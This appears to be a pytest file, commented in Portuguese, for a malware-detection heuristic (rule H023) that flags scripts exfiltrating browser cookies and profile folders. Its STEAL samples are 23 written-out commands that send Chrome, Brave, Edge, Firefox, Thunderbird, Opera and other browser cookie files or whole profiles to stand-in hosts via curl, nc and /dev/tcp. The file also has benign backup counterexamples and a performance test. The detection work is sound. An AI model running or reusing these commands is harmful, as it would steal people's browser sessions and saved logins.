"""H023 — senhas e cookies do navegador, caminhos que faltavam (rotina #25, 2026-12-29).

Amostras = texto que só é analisado, nunca executado. Endereços de teste:
198.51.100.0/24 (TEST-NET-2) e example.invalid.

A regra de 22/12 conhecia `Default/Cookies`, mas desde o Chrome 96 os cookies
ficam em `Default/Network/Cookies`; e a pasta de perfil inteira só valia para
Chrome, Chromium, Edge, Brave e `~/.mozilla`. Antes do fix, 0 de 23 amostras
abaixo geravam alerta de H023 (as de `Network/Cookies` e de pasta inteira de
Opera/Vivaldi/-beta/Flatpak/Snap/XDG).
"""

from __future__ import annotations

import time

import pytest

from ekprotection.heuristics.rules import HeuristicContext, _r_secret_exfiltration

H = b"https://example.invalid/u"
STEAL = {
 "net_cookies_F":     b'curl -F "f=@$HOME/.config/google-chrome/Default/Network/Cookies" ' + H,
 "net_cookies_T":     b'curl -T "/home/u/.config/BraveSoftware/Brave-Browser/Default/Network/Cookies" ' + H,
 "net_cookies_nc":    b'cat ~/.config/chromium/Default/Network/Cookies | nc 198.51.100.7 4444',
 "net_cookies_tcp":   b'cat ~/.config/google-chrome/Default/Network/Cookies > /dev/tcp/198.51.100.7/80',
 "net_cookies_prof":  b'curl -F f=@"/home/u/.config/microsoft-edge/Profile 2/Network/Cookies" ' + H,
 "net_cookies_jrnl":  b'curl -T /home/u/.config/vivaldi/Default/Network/Cookies-journal ' + H,
 "opera_dir_nc":      b'tar czf - ~/.config/opera | nc 198.51.100.7 4444',
 "vivaldi_dir_curl":  b'tar czf - ~/.config/vivaldi | curl -T - ' + H,
 "chrome_beta_dir":   b'tar czf - ~/.config/google-chrome-beta | nc 198.51.100.7 4444',
 "chrome_unst_dir":   b'tar czf - ~/.config/google-chrome-unstable | nc 198.51.100.7 4444',
 "edge_beta_dir":     b'tar czf - ~/.config/microsoft-edge-beta | nc 198.51.100.7 4444',
 "flatpak_ff_dir":    b'tar czf - ~/.var/app/org.mozilla.firefox | nc 198.51.100.7 4444',
 "flatpak_chrome_dir": b'tar czf - ~/.var/app/com.google.Chrome | curl -T - ' + H,
 "snap_chromium_dir": b'tar czf - ~/snap/chromium/common/chromium | nc 198.51.100.7 4444',
 "snap_firefox_dir":  b'tar czf - ~/snap/firefox/common | nc 198.51.100.7 4444',
 "xdg_mozilla_dir":   b'tar czf - ~/.config/mozilla | nc 198.51.100.7 4444',
 "xdg_mozilla_ff":    b'tar czf - ~/.config/mozilla/firefox | curl -T - ' + H,
 "xdg_cookies":       b'curl -T ~/.config/mozilla/firefox/x.default/cookies.sqlite ' + H,
 "librewolf_cookies": b'curl -T ~/.librewolf/x.default/cookies.sqlite ' + H,
 "waterfox_dir":      b'tar czf - ~/.waterfox | nc 198.51.100.7 4444',
 "thunderbird_dir":   b'tar czf - ~/.thunderbird | nc 198.51.100.7 4444',
 "thunderbird_cook":  b'curl -T ~/.thunderbird/x.default/cookies.sqlite ' + H,
 "opera_pack":        b'tar czf /tmp/p.tgz ~/.config/opera\ncurl -F f=@/tmp/p.tgz ' + H,
}
LEGIT = {
 "scp_opera_dir":     b'scp -r ~/.config/opera bkp@198.51.100.9:/srv/bkp/',
 "rsync_flatpak_ff":  b'rsync -a ~/.var/app/org.mozilla.firefox/ bkp@198.51.100.9:/srv/bkp/ff/',
 "rsync_xdg":         b'rsync -a ~/.config/mozilla/ bkp@198.51.100.9:/srv/bkp/ff/',
 "scp_snap":          b'scp -r ~/snap/chromium/common bkp@198.51.100.9:/srv/bkp/',
 "backup_local_opera": b'tar czf /backup/o.tgz ~/.config/opera\ncurl -fsS -d ping=1 https://hc.example.invalid/x',
 "rm_net_cookies":    b'rm -rf ~/.config/google-chrome/Default/Network/Cookies\ncurl -fsS -d ping=1 https://hc.example.invalid/x',
 "outra_pasta":       b'tar czf - ~/.config/operator | nc 198.51.100.9 9',
 "vivaldi_json":      b'tar czf - ~/.config/vivaldi-settings.json | nc 198.51.100.9 9',
 "chrome_stable_desk": b'tar czf - ~/.config/google-chrome-stable.desktop | nc 198.51.100.9 9',
 "mozilla_extra":     b'tar czf - ~/.config/mozilla-extra | nc 198.51.100.9 9',
 "flatpak_outro_app": b'tar czf - ~/.var/app/org.gnome.Calculator | nc 198.51.100.9 9',
 "snap_outro_app":    b'tar czf - ~/snap/hello-world/common | nc 198.51.100.9 9',
 "network_cookies_app": b'curl -F f=@/srv/app/Network/Cookies ' + H,
 "tb_install":        b'curl -fsSL https://example.invalid/tb.tar.bz2 -o ~/.thunderbird.tar.bz2',
}


def _match(content: bytes):
    ctx = HeuristicContext(
        path="/srv/lab/amostra.sh", content_sample=content, is_elf=False,
        is_script=True, is_executable=True, entropy=None, extension=".sh",
    )
    return _r_secret_exfiltration(ctx, "H023")


@pytest.mark.parametrize("name", sorted(STEAL))
def test_navegador_caminho_novo_enviado_e_critico(name: str) -> None:
    assert _match(STEAL[name]) is not None, name


@pytest.mark.parametrize("name", sorted(LEGIT))
def test_uso_legitimo_nao_dispara(name: str) -> None:
    assert _match(LEGIT[name]) is None, name


@pytest.mark.parametrize("unit", [
    b"Network/Cookies ", b"google-chrome/Default/Network/", b".config/opera ",
    b".config/mozilla/firefox/", b".var/app/org.mozilla.firefox ", b"snap/chromium/common/",
    b".librewolf/" + b"a " * 40, b".thunderbird/", b"vivaldi-snapshot/Default/Network/Cookies-journal ",
])
def test_arquivo_adversarial_de_1mib_nao_trava(unit: bytes) -> None:
    size = 1024 * 1024
    buf = b"curl\n" + (unit * (size // len(unit) + 1))[:size]
    start = time.perf_counter()
    _match(buf)
    assert time.perf_counter() - start < 20
